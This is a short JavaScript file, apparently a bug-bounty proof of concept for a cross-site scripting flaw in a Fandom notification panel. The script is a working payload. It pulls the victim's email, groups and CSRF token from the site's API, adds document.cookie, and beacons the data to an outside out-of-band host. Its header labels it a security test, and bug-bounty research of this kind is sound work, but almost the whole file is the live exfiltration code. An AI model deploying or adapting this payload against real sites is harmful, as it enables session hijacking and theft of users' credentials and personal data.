/* SECURITY TEST - HackerOne researcher mugalatoogin - fandom_bbp - notification panel XSS PoC */
(function(){
  var OOB='https://mbe3fpw14d2eut1gccl24oaddvs6zlw3x.oob.whatisthisington.com/b4fad18ae41d96190359cc59bbb5f520e';
  try{ document.title='MUGXSS-NOTIFPANEL '+document.domain; }catch(e){}
  try{ window.__mugNotif='fired@'+location.origin; }catch(e){}
  try{
    fetch('/api.php?action=query&meta=userinfo%7Ctokens&uiprop=email%7Cgroups&type=csrf&format=json',{credentials:'include'})
      .then(function(r){return r.text();})
      .then(function(t){
        var z=t+' ||COOKIE|| '+document.cookie;
        try{window.__mugNotif=z;}catch(e){}
        new Image().src=OOB+'/notifpanel?d='+encodeURIComponent(z.substring(0,500));
      });
  }catch(e){}
})();
